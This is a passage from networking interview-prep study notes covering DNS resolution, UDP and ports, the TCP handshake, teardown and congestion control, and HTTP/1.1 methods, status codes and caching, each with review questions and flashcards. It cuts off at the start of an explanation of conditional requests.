- ICMP types for ping :: Echo request is type 8, echo reply is type 0.
- Why blocking all ICMP is harmful :: It breaks path MTU discovery (fragmentation-needed messages), causing large packets to silently vanish.
- RPKI :: Cryptographic system to validate that an AS is authorised to originate a BGP prefix, mitigating hijacks.

# DNS deep dive
<!-- mins: 11 | tags: networks, dns, caching, load-balancing -->

## The problem

Humans remember `github.com`; networks route `140.82.112.3`. We need a lookup service that is global, fast, always available, and updatable by millions of independent owners. A single central table would be a bottleneck and a single point of failure. DNS is a distributed, hierarchical, heavily cached database.

## Analogy

A library with a hierarchy of directories. The front desk (root) does not know where your book is, but knows which floor handles "com". The "com" floor knows which room handles "example.com". That room (authoritative server) has the actual shelf location. Once you have asked, you write it down (cache) so you do not walk again for a while.

## The hierarchy

```text
                      . (root)
           /           |            \
        com           org            in
       /    \           |              \
  example   google   wikipedia         co
    |                                    \
   www                                  flipkart
```

- Root servers: 13 named identities (a.root-servers.net to m.root-servers.net), each run as hundreds of anycast instances worldwide. They know the TLD nameservers.
- TLD servers: handle `.com`, `.org`, `.in`, and so on. They know each domain's authoritative nameservers.
- Authoritative nameservers: hold the actual records for a zone (e.g. Route 53 or Cloudflare for `example.com`).

## Recursive vs iterative resolution

Your machine runs a stub resolver that sends one recursive query to a recursive resolver (ISP, or public ones like 8.8.8.8 and 1.1.1.1): "give me the final answer".

The recursive resolver then does the legwork with iterative queries, each server replying with a referral rather than the answer:

```text
Stub -> Resolver: www.example.com A?           (recursive)
Resolver -> Root: www.example.com A?           -> "ask .com: a.gtld-servers.net"
Resolver -> .com TLD: www.example.com A?       -> "ask ns1.example.com"
Resolver -> ns1.example.com: www.example.com A? -> "93.184.216.34, TTL 300"
Resolver -> Stub: 93.184.216.34
```

In practice, the resolver has root and popular TLD answers cached, so most lookups need zero or one external query.

## Record types

| Type | Maps | Example |
|---|---|---|
| A | Name to IPv4 | `example.com A 93.184.216.34` |
| AAAA | Name to IPv6 | `example.com AAAA 2606:2800:220:1::248` |
| CNAME | Name to another name (alias) | `www.example.com CNAME example.com` |
| MX | Domain to mail servers, with priority (lower is preferred) | `example.com MX 10 mail1.example.com` |
| NS | Zone to its authoritative nameservers | `example.com NS ns1.provider.net` |
| TXT | Arbitrary text: SPF, DKIM, domain ownership verification | `"v=spf1 include:_spf.google.com ~all"` |
| SOA | Zone metadata: primary server, serial, timers | one per zone |
| PTR | IP to name (reverse DNS) | used in mail server checks |
| SRV / CAA | Service location / which CAs may issue certs | |

CNAME rules: a name with a CNAME cannot have any other record, so you cannot put a CNAME at the zone apex (`example.com`), which needs SOA and NS. DNS providers work around this with ALIAS/ANAME or "CNAME flattening", which resolve the target internally and return A records.

## TTL and caching

Every record has a TTL in seconds. Resolvers, OSes, and browsers cache answers for that long. Even "does not exist" (NXDOMAIN) answers are cached, for a duration set by the SOA record (negative caching).

The trade-off: long TTL means fewer lookups and resilience if authoritative servers have issues; short TTL means faster changes. A standard migration trick: lower the TTL (say from 86400 to 60) a day before changing an IP, make the change, then raise it again.

Caching means changes are not instant. Some resolvers and clients also ignore TTLs and cache longer, so always plan for a tail of stale traffic.

## Transport

DNS uses UDP port 53 for normal queries: one small request, one small response, no handshake. It uses TCP port 53 when responses exceed the UDP size limit (the server sets a truncation flag and the client retries over TCP) and for zone transfers between servers.

Plain DNS is unencrypted and unauthenticated. DNSSEC adds signatures (authenticity, not privacy). DNS over HTTPS (DoH) and DNS over TLS (DoT, port 853) add privacy from on-path observers.

## DNS-based load balancing

- Round-robin: return several A records; clients spread across them. Crude: no health awareness, and caching skews distribution.
- GeoDNS / latency-based routing: return different IPs based on the resolver's location, sending users to the nearest region.
- Weighted and failover records with health checks (e.g. Route 53), removing unhealthy endpoints from answers.

Limitation: DNS steers at the granularity of TTL and resolver, not request. A user behind a resolver far from them may be routed to the wrong region (EDNS Client Subnet helps). For fast failover inside a region, use a load balancer.

## Pitfalls

- Saying the root servers resolve your domain. They only refer you to the TLD.
- Forgetting negative caching: creating a record right after someone queried for it may still return NXDOMAIN for a while.
- Expecting instant failover from a DNS change while clients cache for the full TTL or longer.

### Interview angle

Expect to walk through a full resolution, explain recursive vs iterative, and pick record types for a scenario ("point www to a CDN", "set up email"). In system design, DNS is often the first tier of geo load balancing; mention TTL trade-offs.

### Check yourself
- Who performs iterative queries, and who sends the recursive query? :: The stub resolver on your machine sends a recursive query; the recursive resolver performs iterative queries to root, TLD, and authoritative servers.
- Why can't you put a CNAME at the zone apex? :: A CNAME must be the only record at its name, but the apex must have SOA and NS records.
- When does DNS use TCP? :: For responses too large for UDP (truncated responses) and for zone transfers.
- What should you do before migrating a domain to a new IP? :: Lower the record's TTL well in advance (at least one old TTL earlier), switch, then raise it back.
- What is the main weakness of DNS round-robin as load balancing? :: No health awareness and caching makes distribution uneven and failover slow.

### Flashcards
- A vs AAAA record :: A maps a name to an IPv4 address; AAAA maps it to an IPv6 address.
- CNAME :: Alias from one name to another canonical name; cannot coexist with other records at that name.
- MX record :: Lists mail servers for a domain with priorities; lower number is preferred.
- TXT record uses :: SPF, DKIM, DMARC policies and domain ownership verification.
- Negative caching :: Resolvers cache NXDOMAIN answers for a period defined by the zone's SOA record.
- Root server count :: 13 named root identities, each served by many anycast instances worldwide.
- DNS ports :: UDP/TCP 53; DNS over TLS uses 853; DNS over HTTPS uses 443.
- GeoDNS :: Returns different answers based on the requester's (resolver's) location to route users to nearby servers.

# Transport layer: ports, sockets, multiplexing, UDP
<!-- mins: 8 | tags: networks, transport, udp, ports, sockets -->

## The problem

IP delivers a packet to a machine. But a machine runs a browser, a chat app, a database, and an SSH session at once. Which process gets the packet? The transport layer adds process-to-process delivery using port numbers.

## Analogy

The IP address is a building's street address; the port is the flat number. The postman (IP) gets the letter to the building; the building's mailroom (the OS) puts it in the right flat's box (socket).

## Ports

A port is a 16-bit number (0 to 65535).

- 0 to 1023: well-known ports, needing admin privileges to bind on Unix.
- 1024 to 49151: registered ports.
- Ephemeral ports: picked automatically by the OS for the client side of connections. IANA suggests 49152 to 65535; Linux defaults to 32768 to 60999.

Ports to know:

| Port | Service | Port | Service |
|---|---|---|---|
| 22 | SSH | 443 | HTTPS (and HTTP/3 over UDP) |
| 25 | SMTP | 3306 | MySQL |
| 53 | DNS | 5432 | PostgreSQL |
| 80 | HTTP | 6379 | Redis |
| 123 | NTP (UDP) | 27017 | MongoDB |

## Sockets and the 5-tuple

A socket is the OS endpoint an application reads from and writes to. A TCP connection is uniquely identified by the 5-tuple:

```text
(protocol, source IP, source port, destination IP, destination port)
```

This is why a server listening on port 443 can hold a million connections at once: all share the destination IP and port, but each has a different client IP or client port.

The listening socket only accepts new connections; each `accept()` returns a new connected socket for that 5-tuple.

```text
Server 10.0.0.1:443
  listening socket  (*:* -> 10.0.0.1:443)
  conn A  (198.51.100.7:52011 -> 10.0.0.1:443)
  conn B  (198.51.100.7:52012 -> 10.0.0.1:443)   same client, different port
  conn C  (203.0.113.9:40000  -> 10.0.0.1:443)
```

## Multiplexing and demultiplexing

Multiplexing: on send, the transport layer takes data from many sockets, labels each segment with source and destination ports, and hands them all to IP.

Demultiplexing: on receive, the OS reads the ports (and for TCP the full 5-tuple) and delivers each segment to the right socket. UDP demultiplexes on destination IP and port only, so one UDP socket can receive datagrams from many senders.

## UDP: the minimal transport

UDP adds almost nothing to IP: ports and a checksum. Its header is 8 bytes:

```text
| Source port 16b | Dest port 16b | Length 16b | Checksum 16b |
```

What UDP does not do: no connection setup, no ordering, no retransmission, no flow control, no congestion control. Each `sendto()` becomes one datagram; message boundaries are preserved (unlike TCP's byte stream).

Why choose it:

- No handshake latency: a DNS query is one round trip total.
- No head-of-line blocking: a lost packet does not stall later ones. For live video or game state, a late packet is useless anyway; the next one supersedes it.
- Full control: apps or libraries can build exactly the reliability they need on top. QUIC (and hence HTTP/3) does this.
- Cheap broadcast and multicast, which TCP cannot do.

Typical UDP users: DNS, DHCP, NTP, VoIP and video calls (RTP), online games, streaming telemetry, QUIC, WireGuard VPN.

## TCP vs UDP at a glance

| | TCP | UDP |
|---|---|---|
| Connection | Handshake required | Connectionless |
| Reliability | Retransmits lost data | None |
| Ordering | In-order byte stream | Datagrams may arrive reordered |
| Boundaries | Stream (no message boundaries) | Each datagram is a message |
| Flow and congestion control | Yes | No (app must be careful) |
| Header | 20-60 bytes | 8 bytes |
| Use | Web, APIs, DB, file transfer | DNS, media, games, QUIC |

## Worked example: why TCP has no message boundaries

A client calls `send("HELLO")` then `send("WORLD")`. The server's `recv()` may return "HELLOWORLD" in one call, or "HEL" then "LOWORLD". TCP is a byte stream. Any protocol over TCP must define framing: a length prefix, a delimiter like `\r\n`, or a format such as HTTP's Content-Length.

With UDP, two `sendto()` calls produce two datagrams, and each `recvfrom()` returns exactly one whole datagram (or nothing if lost).

## Pitfalls

- "UDP is unreliable, so never use it for important data." QUIC is reliable and built on UDP; reliability just moves into user space.
- Forgetting that UDP datagrams larger than the path MTU get IP-fragmented, and losing any fragment loses the whole datagram. Keep datagrams small (DNS traditionally kept to 512 bytes, now about 1232 with EDNS).
- Assuming one TCP `recv()` equals one application message.

### Interview angle

"TCP vs UDP, when would you use each?" is near-certain. Give the table, then concrete choices: video call over UDP because late frames are worthless; payments API over TCP because every byte matters. Bonus: explain that a server distinguishes connections by the 5-tuple, not by port alone.

### Check yourself
- What uniquely identifies a TCP connection? :: The 5-tuple: protocol, source IP, source port, destination IP, destination port.
- How can one server port handle many simultaneous clients? :: Each connection has a different client IP/port, so the 5-tuples differ even though the server IP and port are the same.
- What fields does the UDP header contain? :: Source port, destination port, length, checksum (8 bytes total).
- Why do protocols on TCP need explicit framing? :: TCP is a byte stream with no message boundaries, so reads may split or merge application messages.

### Flashcards
- Ephemeral port :: Temporary port the OS assigns to the client side of a connection (Linux default 32768-60999).
- Socket :: An OS endpoint for network I/O; a connected TCP socket corresponds to one 5-tuple.
- Demultiplexing :: Delivering incoming segments to the correct socket using port numbers (and the full 5-tuple for TCP).
- UDP header size :: 8 bytes: source port, destination port, length, checksum.
- Why games and calls use UDP :: No handshake and no head-of-line blocking; late data is useless, so retransmission does not help.
- Common ports: SSH, DNS, HTTP, HTTPS :: 22, 53, 80, 443.
- Database ports: MySQL, PostgreSQL, Redis :: 3306, 5432, 6379.

# TCP: handshake, teardown, TIME_WAIT, reliability, flow control
<!-- mins: 13 | tags: networks, tcp, handshake, flow-control -->

## The problem

IP is best effort: packets can be lost, duplicated, reordered, or corrupted, and the receiver may be too slow to keep up. Applications want something far simpler: a reliable, ordered stream of bytes, like reading a file. TCP builds that illusion on top of an unreliable network.

## Analogy

Sending a book by post, one numbered page per envelope. The receiver sends back "I have everything up to page 41". Missing pages are resent; duplicates are discarded; pages are reassembled in order. The receiver also says "my desk only has room for 10 more pages", so you do not bury them.

## The TCP header (what matters)

- Source and destination port.
- Sequence number (32 bits): the byte offset of this segment's first data byte in the stream.
- Acknowledgement number: the next byte the sender of this segment expects to receive. ACKs are cumulative.
- Flags: SYN (synchronise), ACK, FIN (finish), RST (reset), PSH (push).
- Window (16 bits): how many more bytes the receiver can accept (flow control).
- Checksum, and options such as MSS, window scale, SACK, and timestamps.

## Three-way handshake

Both sides must agree on starting sequence numbers and confirm that each can send and receive.

```text
Client (CLOSED)                                   Server (LISTEN)
  | -- SYN, seq=1000 -----------------------------> |   SYN_SENT / SYN_RCVD
  | <- SYN+ACK, seq=5000, ack=1001 ---------------- |
  | -- ACK, seq=1001, ack=5001 -------------------> |   both ESTABLISHED
```

The initial sequence numbers (1000, 5000 here) are random, which makes it hard for attackers to inject spoofed segments and avoids confusion with old connections. SYN and FIN each consume one sequence number, which is why the ACK is ISN + 1.

Why three, not two? With two messages the server could not know the client received its sequence number. The third message confirms both directions. It also protects against a delayed duplicate SYN from an old connection creating a bogus connection: the client would reject the unexpected SYN-ACK with an RST.

## Worked example: sequence and ACK numbers

After the handshake above, the client sends 100 bytes with seq=1001. The server replies ack=1101 ("I have everything before byte 1101"). The client sends 200 more bytes at seq=1101; the server acks 1301.

If the segment at 1101 is lost but a later one at 1301 arrives, the server keeps sending ack=1101 (a duplicate ACK) because ACKs are cumulative. With the SACK option, it can also say "I have 1301-1500", so the sender only resends the gap.

## Reliability: retransmission

- Retransmission timeout (RTO): the sender keeps a timer per unacknowledged data. TCP continuously estimates RTT (smoothed RTT plus four times its mean deviation) to set the timeout. On expiry, it resends and doubles the RTO (exponential backoff).
- Fast retransmit: three duplicate ACKs strongly suggest one segment was lost while later ones arrived, so the sender resends immediately without waiting for the timer.
- The receiver discards duplicates using sequence numbers and buffers out-of-order data until gaps are filled.
- Corruption is detected by the checksum; bad segments are dropped and later retransmitted.

## Flow control: the sliding window

Flow control protects the receiver. Each ACK carries the receive window (rwnd): free space in the receiver's buffer. The sender may have at most rwnd unacknowledged bytes in flight.

```text
Sender's view of the byte stream:
[ acked ][ sent, not acked ][ can send now ][ cannot send yet ]
         |<------- window (rwnd) -------->|
The window slides right as ACKs arrive.
```

If the application stops reading, the buffer fills and rwnd drops to 0. The sender stops and periodically sends a tiny probe (persist timer) to learn when space frees up.

The 16-bit window field caps at 65,535 bytes. The window scale option (negotiated in the SYN) multiplies it by up to 2^14, allowing windows near 1 GB.

## Why window size limits throughput

Throughput is at most window / RTT. The bandwidth-delay product (BDP) is the amount of data that must be in flight to fill the pipe.

Example: 100 Mbps link with 100 ms RTT. BDP = 100 Mbps x 0.1 s = 10 Mb = 1.25 MB. With an unscaled 64 KB window, max throughput is 64 KB / 0.1 s, about 5.2 Mbps, only 5% of the link. Window scaling fixes this.

## Four-way teardown

Each direction closes independently, because TCP is full duplex.

```text
Active closer (A)                      Passive closer (B)
  | -- FIN --------------------------------> |  A: FIN_WAIT_1
  | <- ACK --------------------------------- |  A: FIN_WAIT_2, B: CLOSE_WAIT
  |      (B may still send data: half-close) |
  | <- FIN --------------------------------- |  B: LAST_ACK
  | -- ACK --------------------------------> |  A: TIME_WAIT, B: CLOSED
  |  A waits 2 x MSL, then CLOSED            |
```

The ACK and FIN from B can be combined into one segment when B has nothing left to send. RST is the abrupt alternative: "this connection is dead", sent for example when a SYN hits a port with no listener.

## TIME_WAIT

The side that closes first sits in TIME_WAIT for 2 x MSL (maximum segment lifetime); Linux uses 60 seconds. Two reasons:

1. If the final ACK is lost, B retransmits its FIN. A must still be around to re-ACK it; otherwise A would reply with RST.
2. Old delayed segments from this connection must die out before the same 5-tuple can be reused, so they cannot corrupt a new connection.

The practical problem: a client or proxy that opens and closes many short connections to the same server accumulates thousands of TIME_WAIT sockets and can run out of ephemeral ports. Fixes: reuse connections (keep-alive, connection pools), let the server close instead (moves TIME_WAIT there), widen the ephemeral range, or enable `tcp_tw_reuse` for outgoing connections.

Many sockets in CLOSE_WAIT is different: it means the peer closed but your application never called `close()`. That is a bug in your code, usually a leaked connection.

## SYN flood

An attacker sends many SYNs with spoofed source addresses and never completes the handshake, filling the server's queue of half-open connections. SYN cookies defend by encoding connection state into the server's ISN, so no state is stored until the final ACK proves the client is real.

## Pitfalls

- Confusing flow control (receiver's buffer, rwnd) with congestion control (network capacity, cwnd).
- Thinking TIME_WAIT is on the server. It is on whichever side sends the first FIN.
- Assuming TCP guarantees delivery to the remote application. A successful `send()` only means data entered your kernel buffer.

### Interview angle

Draw the handshake and teardown with states. Explain why three messages, why TIME_WAIT exists, and what CLOSE_WAIT build-up means. Production follow-up: "your service has 30,000 TIME_WAIT sockets, what do you do?" Answer with connection pooling and keep-alive first.

### Check yourself
- Client ISN is 300 and server ISN is 900. What are seq and ack in the SYN-ACK and final ACK? :: SYN-ACK: seq=900, ack=301. Final ACK: seq=301, ack=901.
- Why does TIME_WAIT last 2 x MSL? :: To re-ACK a retransmitted final FIN if the last ACK was lost, and to let old duplicate segments expire before the 5-tuple is reused.
- What does a large number of CLOSE_WAIT sockets indicate? :: The remote side closed, but the local application has not closed its socket: a connection leak bug.
- What is the maximum throughput with a 64 KB window and 50 ms RTT? :: 65,536 bytes / 0.05 s, about 1.3 MB/s or roughly 10.5 Mbps, regardless of link speed.
- What triggers fast retransmit? :: Three duplicate ACKs for the same sequence number.

### Flashcards
- TCP three-way handshake :: SYN (seq=x), SYN-ACK (seq=y, ack=x+1), ACK (ack=y+1).
- Meaning of a TCP ACK number :: The next byte expected; all bytes before it have been received (cumulative).
- Flow control :: Receiver advertises rwnd (free buffer space); sender keeps unacknowledged bytes at or below it.
- TIME_WAIT :: State of the active closer for 2 x MSL after the final ACK, ensuring clean shutdown and expiry of old segments.
- Bandwidth-delay product :: Bandwidth x RTT; the bytes in flight needed to fully use a link.
- Window scale option :: Negotiated in SYN; shifts the 16-bit window by up to 14 bits to allow windows near 1 GB.
- SYN cookies :: Defence against SYN floods that encodes connection state in the server ISN so no state is kept for half-open connections.
- RST :: TCP flag that aborts a connection immediately, e.g. when a SYN reaches a closed port.

# TCP congestion control and head-of-line blocking
<!-- mins: 10 | tags: networks, tcp, congestion-control, hol-blocking -->

## The problem

Flow control stops a sender from overwhelming the receiver. But the network in between can also be overwhelmed: a router with a full queue drops packets. If every sender kept blasting, everyone would retransmit, queues would stay full, and useful throughput would collapse. This happened on the 1980s internet (congestion collapse).

Congestion control makes each sender probe for available capacity and back off when it detects congestion, so many flows share a bottleneck fairly.

## Analogy

Merging onto a highway with no traffic report. You accelerate quickly while the road looks empty, then ease up gently, and when you see brake lights (loss) you slow down sharply.

## The congestion window

The sender keeps a congestion window (cwnd), its own estimate of how much the network can absorb. The amount actually in flight is:

```text
in-flight limit = min(cwnd, rwnd)
```

rwnd comes from the receiver (flow control); cwnd is never sent on the wire. TCP infers congestion mainly from packet loss (and, with ECN, from routers marking packets).

## Slow start

Despite the name, growth is exponential. cwnd starts at the initial window (10 segments on modern Linux) and grows by one MSS per ACK received, which doubles cwnd every RTT. This continues until cwnd reaches the slow-start threshold (ssthresh) or a loss occurs.

## Congestion avoidance

Above ssthresh, growth becomes linear: about one MSS per RTT (each ACK adds MSS x MSS / cwnd). The sender is now close to capacity and probes gently.

## Reacting to loss

- Timeout (RTO expires): a severe signal, since nothing is getting through. Classic TCP sets ssthresh = cwnd / 2 and resets cwnd to 1 MSS, then slow-starts again.
- Three duplicate ACKs: a mild signal, since later segments are still arriving. Fast retransmit resends the missing segment immediately; fast recovery (TCP Reno) sets ssthresh = cwnd / 2 and cwnd = ssthresh, continuing in congestion avoidance without dropping to 1.

## AIMD and the sawtooth

Additive increase, multiplicative decrease: add 1 MSS per RTT, halve on loss. When several flows share a link, AIMD converges toward each getting a fair share, because halving hurts big flows more than small ones.

## Worked example (units of MSS, starting at 1 for clarity)

ssthresh = 16.

```text
RTT:   1  2  3  4   5   6   7   8   9   10  11  12
cwnd:  1  2  4  8  16  17  18  19  20   10  11  12
       |-- slow start --|-- congestion avoidance --|
                                     ^ 3 dup ACKs at cwnd 20:
                                       ssthresh = 10, cwnd = 10 (Reno)
If it had been a timeout instead: ssthresh = 10, cwnd = 1, slow start again.
```

Plotting cwnd over time gives the famous sawtooth.

## Modern algorithms

- CUBIC (default on Linux, Windows, macOS): grows cwnd as a cubic function of time since the last loss, ramping up faster on high-bandwidth long-distance links where Reno's 1 MSS per RTT is far too slow.
- BBR (Google): does not treat loss as the main signal. It models the bottleneck bandwidth and minimum RTT and paces sending to match, avoiding bloated router queues (bufferbloat). Useful on lossy links such as mobile.

## Why short connections are slow

A new connection starts in slow start, so a small API call finishes before cwnd grows. A 1 MB transfer at 10 MSS initial window needs several RTTs just to ramp up. This is a big reason to reuse connections (keep-alive, HTTP/2) rather than open new ones.

## Head-of-line (HOL) blocking

TCP delivers bytes strictly in order. If segment 5 is lost, segments 6 to 50 may already sit in the receiver's buffer, but the application cannot read any of them until 5 is retransmitted, at least one extra RTT.

This matters when unrelated data shares one connection. In HTTP/2, many requests are multiplexed on one TCP connection; one lost packet belonging to an image stalls the CSS and JSON streams too. HTTP/3 over QUIC fixes this by doing per-stream ordering on top of UDP.

There is also HTTP-level HOL blocking in HTTP/1.1: responses on one connection must come back in request order, so a slow response blocks the ones behind it.

## Nagle's algorithm

Sending many tiny segments (a 1-byte payload with 40 bytes of headers) wastes bandwidth. Nagle's algorithm: if there is unacknowledged data in flight, buffer small writes until an ACK arrives or a full segment accumulates.

Combined with delayed ACKs (the receiver waits up to about 40 to 200 ms hoping to piggyback the ACK), Nagle can add noticeable latency to request-response protocols that do write-write-read. Latency-sensitive apps (games, RPC frameworks, Redis clients, interactive SSH) set `TCP_NODELAY` to disable it.

## Pitfalls

- Treating slow start as slow: it is exponential growth; it is "slow" only relative to blasting the full window at once.
- Mixing up the two windows: rwnd is the receiver's limit, cwnd the network's.
- Assuming HTTP/2 eliminates all HOL blocking. It removes HTTP-level HOL but keeps TCP-level HOL.

### Interview angle

Expect "explain TCP congestion control" or "flow control vs congestion control". Walk through slow start, congestion avoidance, and the two loss reactions, then mention CUBIC and BBR. The link from TCP HOL blocking to HTTP/3 is a favourite follow-up.

### Check yourself
- What is the difference between flow control and congestion control? :: Flow control protects the receiver using rwnd; congestion control protects the network using cwnd; the sender uses min(cwnd, rwnd).
- How does cwnd grow in slow start vs congestion avoidance? :: Slow start doubles cwnd every RTT (exponential); congestion avoidance adds about one MSS per RTT (linear).
- How does Reno react to three duplicate ACKs vs a timeout? :: Dup ACKs: fast retransmit, ssthresh = cwnd/2, cwnd = ssthresh. Timeout: ssthresh = cwnd/2, cwnd = 1 MSS and slow start.
- Why does HTTP/2 still suffer from head-of-line blocking? :: All streams share one TCP connection, which delivers bytes in order, so one lost packet stalls every stream.
- What does TCP_NODELAY do? :: Disables Nagle's algorithm so small writes are sent immediately.

### Flashcards
- cwnd :: Congestion window: sender-side estimate of how much data the network can carry; never sent on the wire.
- ssthresh :: Slow-start threshold: cwnd value where growth switches from exponential to linear.
- AIMD :: Additive increase, multiplicative decrease; converges to fair sharing and produces the sawtooth pattern.
- Fast recovery :: After fast retransmit, halve cwnd instead of resetting to 1, and continue in congestion avoidance.
- CUBIC :: Default Linux congestion control; cwnd grows as a cubic function of time since the last loss.
- BBR :: Congestion control that models bottleneck bandwidth and min RTT instead of reacting mainly to loss.
- TCP head-of-line blocking :: A lost segment blocks delivery of all later bytes until it is retransmitted, because TCP is strictly ordered.
- Nagle plus delayed ACK problem :: Small writes wait for an ACK that the receiver delays, adding tens to hundreds of ms of latency.

# HTTP/1.1: requests, methods, status codes, headers
<!-- mins: 12 | tags: networks, http, rest, status-codes, idempotency -->

## The problem

TCP gives you a byte stream; it says nothing about what the bytes mean. HTTP is the agreed language for "give me this resource" and "here it is", so any browser can talk to any server. It is text-based in HTTP/1.1, which makes it easy to read and debug.

## Request anatomy

```text
POST /api/orders HTTP/1.1            <- request line: method, target, version
Host: shop.example.com               <- headers
Content-Type: application/json
Content-Length: 27
Authorization: Bearer eyJhbGciOi...
                                     <- blank line (CRLF) ends headers
{"item":"book","qty":2}              <- body
```

## Response anatomy

```text
HTTP/1.1 201 Created                 <- status line
Content-Type: application/json
Location: /api/orders/981
Content-Length: 31

{"id":981,"status":"pending"}
```

Lines end with CRLF. The `Host` header is mandatory in HTTP/1.1; it is what lets one IP serve many websites (virtual hosting).

How does the receiver know where the body ends? Either `Content-Length: N`, or `Transfer-Encoding: chunked`, where the body is sent in size-prefixed chunks ending with a zero-length chunk (used when the size is not known in advance, such as streaming).

## Methods, safety, and idempotency

Safe: the request does not change server state (read-only). Idempotent: making the same request N times has the same effect on the server as making it once.

| Method | Purpose | Safe | Idempotent | Body |
|---|---|---|---|---|
| GET | Read a resource | Yes | Yes | No |
| HEAD | GET without the body (check headers) | Yes | Yes | No |
| OPTIONS | Ask what is allowed (CORS preflight) | Yes | Yes | No |
| POST | Create, or any non-idempotent action | No | No | Yes |
| PUT | Replace the resource at this URL entirely | No | Yes | Yes |
| PATCH | Partially modify | No | Not guaranteed | Yes |
| DELETE | Remove | No | Yes | Usually no |

Why idempotency matters: networks fail mid-request. If a client times out on a PUT, it can safely retry. Retrying a POST might create two orders or charge a card twice. Payment APIs solve this with an `Idempotency-Key` header: the server stores the result per key and returns the same result on retries.

Note that idempotency is about server state, not the response: a second DELETE may return 404 instead of 204, but the state (resource gone) is the same.

## Status codes by family

1xx informational:
- 100 Continue: send the body (used with `Expect: 100-continue`).
- 101 Switching Protocols: e.g. upgrading to WebSocket.

2xx success:
- 200 OK. 201 Created (with a `Location` header). 202 Accepted (queued for async processing). 204 No Content. 206 Partial Content (range requests, video seeking, resumable downloads).

3xx redirection:
- 301 Moved Permanently and 308 Permanent Redirect (308 must keep the method and body).
- 302 Found and 307 Temporary Redirect (307 must keep the method and body; 302 is often changed to GET by clients).
- 303 See Other: after a POST, go GET this URL (post-redirect-get pattern).
- 304 Not Modified: your cached copy is still valid.

4xx client error:
- 400 Bad Request (malformed). 401 Unauthorized (actually means unauthenticated: who are you?). 403 Forbidden (I know who you are; you may not). 404 Not Found. 405 Method Not Allowed. 409 Conflict (e.g. version conflict, duplicate). 412 Precondition Failed. 413 Payload Too Large. 415 Unsupported Media Type. 422 Unprocessable Content (well-formed but semantically invalid). 429 Too Many Requests (rate limited, often with `Retry-After`).

5xx server error:
- 500 Internal Server Error. 502 Bad Gateway (proxy got an invalid response from upstream). 503 Service Unavailable (overloaded or in maintenance). 504 Gateway Timeout (proxy timed out waiting for upstream).

## Headers worth knowing

- Request: `Host`, `Accept`, `Accept-Encoding`, `Authorization`, `Cookie`, `User-Agent`, `If-None-Match`, `Origin`.
- Response: `Content-Type`, `Content-Encoding`, `Cache-Control`, `ETag`, `Set-Cookie`, `Location`, `Retry-After`.
- Both: `Content-Length`, `Connection`.

Content negotiation: the client says `Accept: application/json` and `Accept-Encoding: gzip, br`; the server picks and states what it chose in `Content-Type` and `Content-Encoding`.

## Persistent connections

HTTP/1.0 opened a new TCP connection per request, paying the handshake and slow start each time. HTTP/1.1 connections are persistent by default (keep-alive): many requests reuse one connection, until one side sends `Connection: close` or an idle timeout fires.

But one connection carries one request at a time. Pipelining (sending several requests without waiting) exists in the spec, but responses must come back in order, so a slow response blocks the rest, and buggy proxies made it unusable. Browsers therefore open about 6 parallel connections per origin, which is why old sites "sharded" assets across multiple domains.

## Statelessness

Each HTTP request is self-contained: the server does not need to remember earlier requests to understand this one. This makes horizontal scaling easy, since any server can handle any request.

State that must persist (login, cart) is carried explicitly: cookies with a session ID, or a token in the `Authorization` header, with the real state in a database or cache.

## Pitfalls

- Using GET for actions that change state. Crawlers, prefetchers, and caches assume GET is safe.
- Returning 200 with `{"error": ...}` in the body. Monitoring, caches, and clients rely on status codes.
- Confusing 401 and 403.
- Treating 502 and 504 as app bugs at the proxy. They usually mean the upstream crashed (502) or was slow (504).

### Interview angle

Expect: "difference between PUT and POST", "PUT vs PATCH", "is DELETE idempotent?", "what does 502 vs 504 mean?", "how do you make a payment POST safe to retry?" (idempotency keys). Knowing 401 vs 403 and 301 vs 302 vs 307/308 cleanly is a quick credibility win.

### Check yourself
- Which methods are idempotent but not safe? :: PUT and DELETE.
- How do you make a POST safe to retry? :: Client sends a unique Idempotency-Key; the server stores the outcome per key and returns it on repeats instead of re-executing.
- What is the difference between 401 and 403? :: 401: not authenticated (missing or invalid credentials). 403: authenticated but not authorised for this resource.
- What is the difference between 502 and 504? :: 502: the proxy got an invalid response or connection failure from upstream. 504: the proxy timed out waiting for upstream.
- How does a receiver know where an HTTP/1.1 body ends? :: From Content-Length, or with Transfer-Encoding: chunked, a terminating zero-length chunk.

### Flashcards
- Safe HTTP method :: Does not change server state: GET, HEAD, OPTIONS.
- Idempotent HTTP method :: Repeating it has the same server-side effect as doing it once: GET, HEAD, OPTIONS, PUT, DELETE.
- PUT vs PATCH :: PUT replaces the whole resource (idempotent); PATCH applies a partial change (not guaranteed idempotent).
- 301 vs 302 vs 307 vs 308 :: 301/308 permanent, 302/307 temporary; 307 and 308 must preserve the method and body.
- 303 See Other :: Redirect telling the client to GET another URL, used in post-redirect-get.
- 429 :: Too Many Requests: rate limited; usually paired with Retry-After.
- Why Host header is required :: Lets one IP address serve many sites (virtual hosting).
- HTTP/1.1 keep-alive :: Connections are persistent by default, so multiple requests reuse one TCP connection sequentially.

# HTTP caching: Cache-Control, ETags, conditional requests, CDNs
<!-- mins: 10 | tags: networks, http, caching, cdn -->

## The problem

The fastest request is the one never made. Caching avoids repeating network round trips and server work for data that has not changed. The hard part is correctness: knowing when a cached copy is still valid.

## Where caches live

```text
Browser cache  ->  Forward proxy  ->  CDN edge  ->  Reverse proxy  ->  Origin server
 (private)          (shared)          (shared)      (shared)
```

A private cache serves one user. A shared cache serves many users, so it must never store personalised responses unless told it is safe.

## Two mechanisms: freshness and validation

1. Freshness: the response says how long it can be reused without asking the server. While fresh, the cache serves it with zero network traffic.
2. Validation: once stale, the cache asks the server "has this changed?". If not, the server sends a tiny 304 Not Modified instead of the full body.

## Cache-Control directives

| Directive | Meaning |
|---|---|
| `max-age=3600` | Fresh for 3600 s from when it was generated |
| `s-maxage=600` | Overrides max-age for shared caches (CDNs) only |
| `public` | Any cache may store it, even if the request had auth |
| `private` | Only the browser may store it, not shared caches |
| `no-cache` | May store, but must revalidate before every use |
| `no-store` | Must not store at all (sensitive data) |
| `must-revalidate` | Once stale, must not serve without successful revalidation |
| `immutable` | Will never change during its freshness; do not revalidate even on reload |
| `stale-while-revalidate=60` | May serve stale for 60 s while refreshing in the background |

The most common confusion: `no-cache` does not mean "do not cache". It means "always check first". Use `no-store` to forbid storage.

The older `Expires` header gives an absolute date; `max-age` takes precedence when both exist.

## Validators: ETag and Last-Modified

The server attaches a validator to the response:

- `ETag: "a1b2c3"`: an opaque version identifier, often a hash of the content.
- `Last-Modified: Tue, 08 Dec 2026 10:00:00 GMT`: a timestamp with one-second resolution.

Later the client revalidates with a conditional request:

